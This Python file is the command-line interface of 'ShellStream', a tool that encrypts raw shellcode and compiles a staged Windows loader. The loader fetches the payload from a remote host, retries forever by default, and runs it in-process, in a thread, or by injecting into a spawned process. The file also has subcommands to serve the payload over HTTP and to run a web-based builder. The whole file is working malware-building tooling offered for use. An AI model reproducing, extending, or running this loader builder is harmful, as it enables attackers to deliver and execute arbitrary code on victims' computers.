"""Command line interface for ShellStream."""

from __future__ import annotations

import argparse
import math
import shlex
import sys
import tempfile
from pathlib import Path
from typing import Optional

from . import __version__
from .builder import BuildError, build_loader
from .compiler import CompilerError
from .crypto import parse_payload_header
from .model import (
    BuildConfig,
    ConfigError,
    DEFAULT_TARGET_PROCESS,
    DEFAULT_USER_AGENT,
    parse_header_arg,
    parse_hex_key,
)
from .payload_server import add_serve_arguments, run_serve_args
from .webui import run_webui


def _build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="shellstream",
        description=(
            "ShellStream: build a staged shellcode loader with encrypted remote "
            "payload delivery, or run its builder UI/server."
        ),
    )
    parser.add_argument(
        "--version", action="version", version=f"ShellStream {__version__}"
    )
    subparsers = parser.add_subparsers(dest="command", required=True)

    build = subparsers.add_parser(
        "build",
        help="Encrypt shellcode, generate the loader config and compile loader.exe",
    )
    build.add_argument("--shellcode", required=True, help="Raw shellcode file")
    build.add_argument("--host", required=True, help="Payload server host/IP")
    build.add_argument("--port", type=int, default=8080, help="Payload server port")
    build.add_argument(
        "--path", default="/payload.bin", help="URL path of the encrypted payload"
    )
    build.add_argument("--https", action="store_true", help="Use HTTPS (WinHTTP)")
    build.add_argument(
        "--user-agent", default=DEFAULT_USER_AGENT, help="HTTP User-Agent header"
    )
    build.add_argument(
        "--header",
        default="",
        metavar="NAME: VALUE",
        help="Optional custom HTTP request header",
    )
    build.add_argument(
        "--enc",
        choices=("aes", "xor", "none"),
        default="aes",
        help="Payload encryption algorithm (default: aes)",
    )
    build.add_argument(
        "--key",
        default="",
        help="Encryption key as hex (auto-generated when omitted)",
    )
    build.add_argument(
        "--method",
        choices=("self", "thread", "spawn"),
        default="thread",
        help="Shellcode execution method (default: thread)",
    )
    build.add_argument(
        "--target",
        default=DEFAULT_TARGET_PROCESS,
        help="Target process for --method spawn",
    )
    build.add_argument(
        "--retry-delay",
        type=float,
        default=5.0,
        help="Seconds between failed download attempts (default: 5)",
    )
    build.add_argument(
        "--max-attempts",
        type=int,
        default=0,
        help="Maximum download attempts; 0 retries forever (default: 0)",
    )
    build.add_argument(
        "--out", default="dist", help="Output directory (default: dist)"
    )
    build.add_argument(
        "--compiler",
        choices=("auto", "mingw", "msvc"),
        default="auto",
        help="Compiler selection (default: auto)",
    )
    build.add_argument(
        "--no-compile",
        action="store_true",
        help="Only generate payload.bin and the config header",
    )
    build.add_argument(
        "--debug",
        action="store_true",
        help="Compile with SS_DEBUG (OutputDebugString logging)",
    )

    web = subparsers.add_parser("web", help="Run the local web-based builder UI")
    web.add_argument("--host", default="127.0.0.1", help="Bind address")
    web.add_argument("--port", type=int, default=5000, help="Listen port")
    web.add_argument(
        "--builds-dir",
        default=str(Path(tempfile.gettempdir()) / "shellstream-web-builds"),
        help="Directory for web build outputs",
    )

    serve = subparsers.add_parser(
        "serve", help="Serve an encrypted payload over HTTP"
    )
    add_serve_arguments(serve)

    inspect = subparsers.add_parser(
        "inspect", help="Show metadata from an SSP1 payload file"
    )
    inspect.add_argument("--payload", required=True, help="SSP1 payload file")

    return parser


def _serve_command(config: BuildConfig, payload_path: Path) -> str:
    parts = [
        "python3",
        "server/serve.py",
        "--payload",
        str(payload_path),
        "--port",
        str(config.port),
        "--path",
        config.path,
    ]
    if config.header_name:
        parts.extend(["--header", f"{config.header_name}: {config.header_value}"])
    return " ".join(shlex.quote(part) for part in parts)


def _run_build(args: argparse.Namespace) -> int:
    try:
        shellcode = Path(args.shellcode).read_bytes()
    except OSError as exc:
        print(f"error: cannot read shellcode {args.shellcode}: {exc}", file=sys.stderr)
        return 1

    header_name = ""
    header_value = ""
    if args.header:
        try:
            header_name, header_value = parse_header_arg(args.header)
        except ConfigError as exc:
            print(f"error: {exc}", file=sys.stderr)
            return 2

    try:
        key = parse_hex_key(args.key) if args.key else None
    except ConfigError as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2

    if not math.isfinite(args.retry_delay):
        print("error: --retry-delay must be a finite number", file=sys.stderr)
        return 2

    config = BuildConfig(
        host=args.host,
        port=args.port,
        path=args.path,
        https=args.https,
        user_agent=args.user_agent,
        header_name=header_name,
        header_value=header_value,
        encryption=args.enc,
        key=key if key else None,
        method=args.method,
        target_process=args.target,
        retry_delay_ms=int(round(args.retry_delay * 1000)),
        max_attempts=args.max_attempts,
        debug=args.debug,
    )

    try:
        result = build_loader(
            shellcode,
            config,
            args.out,
            compiler_preference=args.compiler,
            no_compile=args.no_compile,
            log_callback=print,
        )
    except (BuildError, ConfigError, CompilerError, ValueError, OSError) as exc:
        print(f"\n[!] Build failed: {exc}", file=sys.stderr)
        return 1

    print("")
    print(f"[+] Output directory: {result.output_dir}")
    scheme = "https" if result.config.https else "http"
    print(
        f"    target: {scheme}://{result.config.host}:{result.config.port}"
        f"{result.config.path}"
    )
    key_length = len(result.config.key or b"")
    print(
        f"    encryption: {result.config.encryption} "
        f"({key_length}-byte key), method: {result.config.method}"
    )
    if args.no_compile:
        print(
            "    NOTE: compilation skipped; generated/config_generated.h contains "
            "the encryption key"
        )
    else:
        print("    next: serve only payload.bin, for example:")
        payload_path = result.files["payload.bin"]
        print(f"      {_serve_command(result.config, payload_path)}")
        print("    do not serve the whole output directory")
    return 0


def _run_inspect(args: argparse.Namespace) -> int:
    try:
        blob = Path(args.payload).read_bytes()
        info = parse_payload_header(blob)
    except (OSError, ValueError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 1

    body = info["body"]
    print(f"payload:      {args.payload}")
    print(f"magic:        {info['magic']}")
    print(f"algorithm:    {info['algorithm']} (id {info['algorithm_id']})")
    print(f"plaintext:    {info['plain_size']} bytes")
    print(f"ciphertext:   {len(body)} bytes")
    print(f"crc32:        0x{info['crc32']:08x}")
    print(f"iv:           {info['iv'].hex() or '(empty)'}")
    return 0


def _run_web(args: argparse.Namespace) -> int:
    try:
        run_webui(args.host, args.port, args.builds_dir)
    except SystemExit as exc:
        print(exc, file=sys.stderr)
        return 1
    return 0


def main(argv: Optional[list[str]] = None) -> int:
    parser = _build_parser()
    args = parser.parse_args(argv)

    try:
        if args.command == "build":
            return _run_build(args)
        if args.command == "web":
            return _run_web(args)
        if args.command == "serve":
            return run_serve_args(args)
        if args.command == "inspect":
            return _run_inspect(args)
        parser.error(f"unknown command: {args.command}")
    except KeyboardInterrupt:
        print("\n[*] Interrupted", file=sys.stderr)
        return 130
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
